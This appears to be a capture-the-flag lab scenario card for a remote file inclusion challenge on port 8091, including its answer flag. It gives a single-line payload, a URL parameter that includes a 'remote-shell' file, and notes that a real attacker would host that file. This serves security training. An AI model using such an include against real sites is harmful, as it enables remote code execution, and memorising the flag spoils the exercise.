# Scenario 091 — RFI via remote include of attacker URL

**Port:** 8091 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** RFI

Include via `?page=http://localhost/remote-shell.txt` (in lab the file is local; in real life it'd be attacker-hosted).

## Flag
`FLAG{df68056667e358c052d5e1c87a8bdbe1}`
